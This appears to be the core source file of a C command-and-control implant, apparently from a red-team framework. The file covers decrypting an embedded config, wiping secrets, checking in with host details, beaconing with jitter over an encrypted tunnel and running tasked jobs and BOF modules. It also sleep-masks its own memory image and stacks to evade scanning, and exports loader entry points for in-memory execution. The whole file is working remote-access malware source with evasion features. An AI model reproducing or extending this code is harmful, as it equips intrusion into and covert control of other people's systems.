/*
 * agent.c — reference hosted C agent.
 *
 * embedded config -> crypto backend -> selected transport -> session flow.
 * It checks in with the host profile sysinfo.c builds, brings up the message
 * tunnel, runs the in-memory file commands and module dispatch, and reconnects
 * with a fresh check-in when the C2 drops the tunnel while masking the idle
 * intervals between poll windows. Filesystem and identity commands are BOFs,
 * not beacon commands.
 *
 * The encrypted CBOR config, its per-build key and the build-wide magic string
 * are rendered at build time by the Go C2 (lib/cagent, via the Makefile's
 * CONFIG_SRC) and linked as data; embedded_config.h declares the symbols.
 */

#define _POSIX_C_SOURCE 200809L

#include "agent_internal.h"

/* Weak defaults overridden by the generated config_embedded.c. An agent
 * built without a config links but cannot decrypt and exits at startup. A
 * PICO links one config object explicitly, so it has no weak fallbacks. */
#ifndef C2_AGENT_PICO
__attribute__((weak)) const uint8_t c2_embedded_config[] = {0};
__attribute__((weak)) const size_t c2_embedded_config_len = 0;
__attribute__((weak)) const uint8_t c2_magic_string[] = {0};
__attribute__((weak)) const size_t c2_magic_string_len = 0;
__attribute__((weak)) const uint8_t c2_config_key[] = {0};
__attribute__((weak)) const size_t c2_config_key_len = 0;
__attribute__((weak)) const char c2_build_version[] = "N/A";
#endif

/*
 * Idle between C2 lifecycles. The stager owns the mask and publishes its entry
 * point beside the agent; the call runs on this thread after the image has been
 * made writable and XORed. If no mask stub was installed, a supervising parent
 * can reclaim the process instead.
 *
 * The active mask encrypts the agent image and heap (the Linux stager also
 * masks the live thread stacks), so no other thread may execute agent code
 * while it is applied. A SOCKS5 relay manager outlives the BOF that started
 * it, so the mask waits until the last manager is joined and no host call is
 * in flight; until then the agent sleeps like a plain process.
 */
static void agent_sleep(const c2_agent_config *cfg, unsigned secs) {
  /* Join finished workers and wait for the last one to leave the image before
   * an in-process or stager mask encrypts it. */
#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
  if (c2_bof_work_quiesce() != 0 ||
      c2_platform_threads_wait_idle(C2_PLATFORM_WORKER_QUIESCE_MS) != 1) {
#else
  if (c2_platform_threads_wait_idle(C2_PLATFORM_WORKER_QUIESCE_MS) != 1) {
#endif
    c2_platform_sleep_ms(secs * 1000u);
    return;
  }
  /* The stager publishes the mask next to the agent. Use it whenever it is
   * present, even if an older embedded config forgot to set IsRunByStager;
   * a standalone agent has no valid GS block, so bind simply fails. */
  if (c2_stager_mask_available() && c2_stager_masked_sleep(secs) == 0)
    return;
  /* No in-place masker: a supervising parent reclaims the process instead. */
  if (cfg->is_run_by_stager && c2_agent_identity_supervisor_present())
    exit(0);
  c2_platform_sleep_ms(secs * 1000u);
}

static int agent_kill_date_reached(const c2_agent_config *cfg) {
  return c2_bt_kill_date_reached(cfg->kill_date, (int64_t)time(NULL));
}

/* Sleep without outliving the kill date. Returns 0 when the agent should exit
 * instead of sleeping again. */
static int agent_wait(const c2_agent_config *cfg, unsigned secs) {
  int64_t now = (int64_t)time(NULL);
  if (c2_bt_kill_date_reached(cfg->kill_date, now))
    return 0;
  unsigned capped = c2_bt_kill_date_cap(secs, cfg->kill_date, now);
  if (capped == 0)
    return !c2_bt_kill_date_reached(cfg->kill_date, now);
  agent_sleep(cfg, capped);
  return !agent_kill_date_reached(cfg);
}

/* The C agent masks the idle gap between poll windows. The default profile is
 * 30-60s of masked sleep, matching the shipped C agent config. */
#define C2_DEFAULT_POLL_WINDOW 5

static unsigned c2_poll_interval_seconds(const c2_agent_config *cfg) {
  int32_t v =
      cfg != NULL ? __atomic_load_n(&cfg->poll_interval, __ATOMIC_RELAXED) : 0;
  return c2_bt_interval(v);
}

static int32_t poll_jitter_percent(const c2_agent_config *cfg) {
  int32_t v = cfg != NULL ? __atomic_load_n(&cfg->jitter, __ATOMIC_RELAXED) : 0;
  return c2_bt_jitter(v);
}

static uint32_t poll_random_u32(const c2_crypto_backend *be) {
  uint32_t r = 0;
  if (be == NULL || be->random == NULL ||
      be->random(be->ctx, (uint8_t *)&r, sizeof r) != 0)
    r = (uint32_t)time(NULL);
  return r;
}

static unsigned c2_jittered_sleep(const c2_crypto_backend *be,
                                  const c2_agent_config *cfg,
                                  unsigned interval) {
  return c2_bt_jittered(interval, poll_jitter_percent(cfg),
                        poll_random_u32(be));
}

static unsigned c2_poll_sleep_seconds(const c2_crypto_backend *be,
                                      const c2_agent_config *cfg) {
  return c2_jittered_sleep(be, cfg, c2_poll_interval_seconds(cfg));
}

static unsigned c2_initial_delay_seconds(const c2_crypto_backend *be,
                                         const c2_agent_config *cfg) {
  return c2_bt_initial(c2_poll_interval_seconds(cfg), poll_jitter_percent(cfg),
                       poll_random_u32(be));
}

static unsigned c2_backoff_sleep_seconds(const c2_crypto_backend *be,
                                         const c2_agent_config *cfg,
                                         unsigned failures) {
  return c2_bt_backoff(c2_poll_interval_seconds(cfg), failures,
                       poll_jitter_percent(cfg), poll_random_u32(be));
}

/* ------------------------------------------------------------------------- */
/* main */
/* ------------------------------------------------------------------------- */

static int agent_run(void) {
  TRACE("[agent] start\n");
#ifdef C2_PLATFORM_WINDOWS
  if (c2_win_api_init() != 0) {
    TRACE("[agent] windows api resolve failed\n");
    return 1;
  }
#endif
  c2_crypto_backend *be = c2_crypto_open();
  if (be == NULL) {
    TRACE("[agent] no crypto backend\n");
    return 1;
  }

  uint8_t plain[16384];
  size_t plain_len = 0;
  c2_str config_key = c2_str_of((const char *)c2_config_key, c2_config_key_len);
  if (config_key.len == 0) {
    TRACE("[agent] no config key\n");
    return 1;
  }
  c2_status st = c2_config_decrypt(be, config_key, c2_embedded_config,
                                   c2_embedded_config_len, plain, sizeof(plain),
                                   &plain_len);
  if (st != C2_OK) {
    TRACE("[agent] config decrypt failed: %d\n", st);
    return 1;
  }
  TRACE("[agent] config decrypted: %zu bytes\n", plain_len);
  c2_platform_wipe_rodata((void *)c2_config_key, c2_config_key_len);
  c2_platform_wipe_rodata((void *)c2_embedded_config, c2_embedded_config_len);
  c2_str magic = c2_str_of((const char *)c2_magic_string, c2_magic_string_len);

  c2_agent_config cfg;
  memset(&cfg, 0, sizeof(cfg));
  CborParser parser;
  CborValue it;
  if (cbor_parser_init(plain, plain_len, 0, &parser, &it) != CborNoError) {
    TRACE("[agent] cbor init failed\n");
    return 1;
  }
  if ((st = c2_agent_config_decode(&it, &cfg)) != C2_OK) {
    TRACE("[agent] config decode failed: %d\n", st);
    return 1;
  }
  cfg.magic_string = magic;
  g_runtime_cfg = &cfg;
  if (agent_kill_date_reached(&cfg)) {
    TRACE("[agent] kill date reached\n");
    return 0;
  }
  /* The stager maps a mask entry point beside the agent; probe it
   * unconditionally. Non-stager launches fail validation and keep normal
   * sleep behavior. */
  (void)c2_stager_mask_bind();
  TRACE("[agent] cfg host=%.*s http_port=%.*s mode=%.*s\n",
        (int)cfg.cc_address.len, cfg.cc_address.ptr, (int)cfg.cc_http_port.len,
        cfg.cc_http_port.ptr, (int)cfg.c2_channel_mode.len,
        cfg.c2_channel_mode.ptr);

  /* A supervising stager caches the identity scalar across recycled children:
   * the C2 pins the public key at first check-in and rejects a changed key. */
  uint8_t restored_priv[C2_AGENT_KEY_LEN];
  uint8_t restored_pub[C2_P256_PUB_BYTES];
  int have_restored = 0;
  if (cfg.is_run_by_stager && c2_agent_identity_supervisor_present()) {
    int r = c2_agent_identity_import(be, restored_priv, restored_pub);
    if (r > 0)
      have_restored = 1;
  }

  c2_transport transport = c2_transport_create(&cfg);
  c2_agent_session s;
  if ((st = c2_session_init(&s, be, transport, &cfg,
                            have_restored ? restored_priv : NULL)) != C2_OK) {
    TRACE("[agent] session init failed: %d\n", st);
    return 1;
  }
  if (have_restored)
    c2_session_set_identity_pub(&s, restored_pub);
  if (cfg.is_run_by_stager)
    c2_agent_identity_export(s.agent_priv);
  c2_secure_zero(restored_priv, sizeof(restored_priv));
  c2_secure_zero(restored_pub, sizeof(restored_pub));
  /* The PSK is derived in c2_session_init; the build secret is not needed
   * after this point. */
  c2_platform_wipe_rodata((void *)c2_magic_string, c2_magic_string_len);
  cfg.magic_string = c2_str_of(NULL, 0);
  TRACE("[agent] session init ok\n");

  /* In-memory file cache (memfs): entries are gzip-compressed and
   * AES-GCM-encrypted with the build config's file password. */
  c2_memfile mem;
  c2_memfile_init(&mem, be, cfg.password, C2_MEMFILE_DEFAULT_MAX_BYTES);

  /* Host facts for the check-in body, mirroring the Go agent's
   * GatherSystemDetails (identity, OS/arch/kernel, user, process, uptime,
   * IPs, memfs listing, transport label). */
  c2_agent_info info;
  c2_sysinfo_store sysinfo;
  if ((st = c2_gather_agent_info(&info, &cfg, &mem, c2_build_version,
                                 &sysinfo)) != C2_OK) {
    TRACE("[agent] gather info failed: %d\n", st);
    return 1;
  }
  /* Check in once, then beacon on the message route. A short read window
   * means an idle agent closes the tunnel and masks instead of being pinned
   * by the C2's 35-70s HTTP long-poll. Commands issued while it sleeps are
   * queued by the C2 and delivered by the next hello. */
  atomic_int need_checkin = 1;
  unsigned failures = 0;
  g_need_checkin = &need_checkin;
  unsigned initial_delay = c2_initial_delay_seconds(be, &cfg);
  if (initial_delay > 0) {
    initial_delay =
        c2_bt_kill_date_cap(initial_delay, cfg.kill_date, (int64_t)time(NULL));
    if (initial_delay == 0) {
      TRACE("[agent] kill date reached\n");
      return 0;
    }
    TRACE("[agent] initial delay: %us\n", initial_delay);
    /* Not agent_sleep: a stager-run agent must not take the no-mask exit path
     * before it has ever checked in. */
    c2_platform_sleep_ms(initial_delay * 1000u);
  }
  for (;;) {
    if (agent_kill_date_reached(&cfg)) {
      TRACE("[agent] kill date reached, exiting\n");
      return 0;
    }
    if (atomic_load_explicit(&need_checkin, memory_order_acquire)) {
      /* Every agent decides its own removal deadline. The C2 never probes it
       * while the agent sleeps; it keeps the record until this deadline. It is
       * recomputed from the current profile so a pivot tuning is reported. */
      {
        int64_t grace = cfg.offline_grace;
        if (grace <= 0) {
          int32_t pw = __atomic_load_n(&cfg.poll_window, __ATOMIC_RELAXED);
          int32_t window = pw > 0 ? pw : C2_DEFAULT_POLL_WINDOW;
          unsigned interval = c2_poll_interval_seconds(&cfg);
          grace = (int64_t)interval + window + interval / 2;
        }
        info.has_offline_grace = 1;
        info.offline_grace = grace;
      }
      if ((st = c2_session_checkin(&s, &info)) != C2_OK) {
        TRACE("[agent] checkin failed: %d\n", st);
        failures++;
        if (!agent_wait(&cfg, c2_backoff_sleep_seconds(be, &cfg, failures)))
          return 0;
        continue;
      }
      TRACE("[agent] checkin ok\n");
      atomic_store_explicit(&need_checkin, 0, memory_order_release);
      failures = 0;
      if (agent_kill_date_reached(&cfg))
        return 0;
    }

    c2_secureconn msg;
    if ((st = c2_session_open_route(&s, cfg.routes.msg, c2_str_lit(""),
                                    &msg)) != C2_OK) {
      TRACE("[agent] msg route open failed: %d\n", st);
      atomic_store_explicit(&need_checkin, 1, memory_order_release);
      failures++;
      if (!agent_wait(&cfg, c2_backoff_sleep_seconds(be, &cfg, failures)))
        return 0;
      continue;
    }
    if ((st = c2_session_hello(&s, &msg, 1)) != C2_OK) {
      TRACE("[agent] hello failed: %d\n", st);
      c2_secureconn_close(&msg);
      atomic_store_explicit(&need_checkin, 1, memory_order_release);
      failures++;
      if (!agent_wait(&cfg, c2_backoff_sleep_seconds(be, &cfg, failures)))
        return 0;
      continue;
    }
    TRACE("[agent] hello sent\n");
    if (agent_kill_date_reached(&cfg)) {
      c2_secureconn_close(&msg);
      return 0;
    }

    int tunnel_failed = 0;
    for (;;) {
      if (agent_kill_date_reached(&cfg)) {
        c2_secureconn_close(&msg);
        return 0;
      }
      c2_msgtun m;
      memset(&m, 0, sizeof(m));
      int is_job = 0;
      if ((st = c2_session_read(&s, &msg, &m, &is_job)) != C2_OK) {
        if (st == C2_ERR_TIMEOUT) {
          TRACE("[agent] idle poll window elapsed, sleeping\n");
          failures = 0;
          break;
        }
        TRACE("[agent] read failed: %d\n", st);
        tunnel_failed = 1;
        break;
      }
      if (!is_job)
        continue;
      if (agent_kill_date_reached(&cfg)) {
        c2_secureconn_close(&msg);
        return 0;
      }
      TRACE("[agent] job received\n");

      /* Run every job on a detached worker: the tunnel keeps reading commands
       * while a module executes, and one dispatch lock keeps the shared memfs
       * single-writer. If the platform has no threads, run inline. */
      c2_job_ctx *job = job_copy(&m, &s, &mem, &msg);
      if (job != NULL) {
        atomic_fetch_add_explicit(&g_active_jobs, 1, memory_order_acq_rel);
        if (c2_platform_thread_start(job_worker, job) == 0)
          continue;
        atomic_fetch_sub_explicit(&g_active_jobs, 1, memory_order_release);
        job_free(job);
      }

      obuf out = {0};
      while (atomic_flag_test_and_set_explicit(&g_dispatch_lock,
                                               memory_order_acquire))
        ;
      dispatch(&m, &s, &mem, &out);
      (void)c2_session_send_result(&s, &msg, m.job_id, &m.cmd_slice,
                                   (const uint8_t *)out.p, out.len);
      atomic_flag_clear_explicit(&g_dispatch_lock, memory_order_release);
      free(out.p);
    }

    /* Workers send on `msg`; do not close it underneath them. */
    while (atomic_load_explicit(&g_active_jobs, memory_order_acquire) > 0)
      c2_platform_sleep_ms(10);
    c2_secureconn_close(&msg);
    unsigned sleep_secs;
    if (tunnel_failed) {
      atomic_store_explicit(&need_checkin, 1, memory_order_release);
      failures++;
      sleep_secs = c2_backoff_sleep_seconds(be, &cfg, failures);
    } else {
      sleep_secs = c2_poll_sleep_seconds(be, &cfg);
    }
    TRACE("[agent] masked sleep\n");
    if (!agent_wait(&cfg, sleep_secs))
      return 0;
  }
}

/*
 * Linux: exported so a shared-object build (and malasada's raw PIC) can resolve
 * the entry from .dynsym; the agent is built with -fvisibility=hidden.
 * Windows: the DLL exports Run for in-memory or LoadLibrary callers, and main
 * for c-shared-style producers such as crystal_pack that run DllMain and then
 * call the exported main. Both entries block for the life of the agent, so a
 * loader must call one of them on its own thread.
 */
#if defined(_WIN32) && defined(C2_AGENT_DLL_EXPORTS)
__declspec(dllexport) int __cdecl main(void) {
#else
__attribute__((visibility("default"))) int main(void) {
#endif
  return agent_run();
}

#if defined(_WIN32) && defined(C2_AGENT_DLL_EXPORTS)
__declspec(dllexport) int __cdecl Run(void) {
  return agent_run();
}
#endif

/* Crystal Palace PICO entry. The loader calls it at the PICO entry address. */
#if defined(C2_AGENT_PICO)
void go(void *arg) {
  (void)arg;
  agent_run();
}
#endif
